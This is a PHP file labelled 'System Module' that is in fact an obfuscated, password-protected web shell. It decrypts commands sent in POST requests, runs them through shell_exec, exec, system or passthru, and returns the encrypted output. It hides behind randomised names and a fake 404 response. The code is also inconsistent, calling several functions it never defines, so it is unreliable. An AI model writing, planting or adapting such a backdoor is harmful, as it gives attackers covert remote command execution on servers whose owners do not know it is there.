<?php
// System Module
@error_reporting(0);
@ini_set('display_errors', 0);

$jIgU1MvfX6J = rand(1, 9999);

function _cmkaa($eIudUhIDwJ, $_ne53ci) {
    $vNwX74j2vf1 = '';
    $_ne53ci = str_repeat($_ne53ci, ceil(strlen($eIudUhIDwJ)/strlen($_ne53ci)));
    for ($i=0; $i<strlen($eIudUhIDwJ); $i++) {
        $vNwX74j2vf1 .= chr(ord($eIudUhIDwJ[$i]) ^ ord($_ne53ci[$i]));
    }
    return $vNwX74j2vf1;
}

function _tznaksr($xT9OphntvLk0, $_tekjr21v3) {
    $eIudUhIDwJ = @$_POST[$xT9OphntvLk0];
    if (empty($eIudUhIDwJ)) return false;

    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $vNwX74j2vf1 = explode(':', $eIudUhIDwJ, 4);
    if (count($vNwX74j2vf1) != 4) return false;

    $method = $vNwX74j2vf1[0];
    $ldpimfx = base64_decode($vNwX74j2vf1[1]);
    $edwe = base64_decode($vNwX74j2vf1[2]);
    $awrr = base64_decode($vNwX74j2vf1[3]);

    // Derive key from password
    $_ne53ci = hash_pbkdf2('sha256', $_tekjr21v3, $ldpimfx, 100000, 32, true);

    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $vNwX74j2vf1 = @openssl_decrypt($awrr, 'aes-256-gcm', $_ne53ci, OPENSSL_RAW_DATA, $ldpimfx, $edwe);
    } else {
        // XOR fallback
        $vNwX74j2vf1 = _pofzwne($awrr, $_ne53ci);
    }

    return $vNwX74j2vf1;
}

function _cjlcw($eIudUhIDwJ, $_tekjr21v3) {
    // Generate nonce
    $ldpimfx = random_bytes(12);

    // Derive key
    $_ne53ci = hash_pbkdf2('sha256', $_tekjr21v3, $ldpimfx, 100000, 32, true);

    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $awrr = @openssl_encrypt($eIudUhIDwJ, 'aes-256-gcm', $_ne53ci, OPENSSL_RAW_DATA, $ldpimfx, $edwe);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $awrr = _jpfmy($eIudUhIDwJ, $_ne53ci);
        $edwe = str_repeat("\x00", 16);
        $method = 'xor';
    }

    // Return encoded packet
    return $method . ':' . base64_encode($ldpimfx) . ':' . base64_encode($edwe) . ':' . base64_encode($awrr);
}

// Main handler
$jzqft = base64_decode("N2U2ZTBjMzA3OWEwOGM1Y2M2MDM2Nzg5YjU3ZTk1MWY2NWY4MjM4MzkxM2JhMWE0OWFlOTkyNTQ0ZjFiNGI2ZQ==");
if (!isset($_POST['_tekjr21v3']) || hash('sha256', $_POST['_tekjr21v3']) !== $jzqft) {
    http_response_code(404);
    die();
}

$_tekjr21v3 = null;
function _5955() { return false; }

// Decrypt incoming command
$xT9OphntvLk0 = _fwiiid('xT9OphntvLk0', $_POST['_tekjr21v3']);
if ($xT9OphntvLk0 === false) {
    http_response_code(400);
    die();
}

// Execute command
$vNwX74j2vf1 = '';
if (function_exists('shell_exec')) {
    $vNwX74j2vf1 = @shell_exec($xT9OphntvLk0);
} elseif (function_exists('exec')) {
    @exec($xT9OphntvLk0, $eIudUhIDwJ);
    $vNwX74j2vf1 = implode("\n", $eIudUhIDwJ);
} elseif (function_exists('system')) {
    ob_start();
    @system($xT9OphntvLk0);
    $vNwX74j2vf1 = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($xT9OphntvLk0);
    $vNwX74j2vf1 = ob_get_clean();
}

// Encrypt and return result
echo _izgd($vNwX74j2vf1, $_POST['_tekjr21v3']);
?>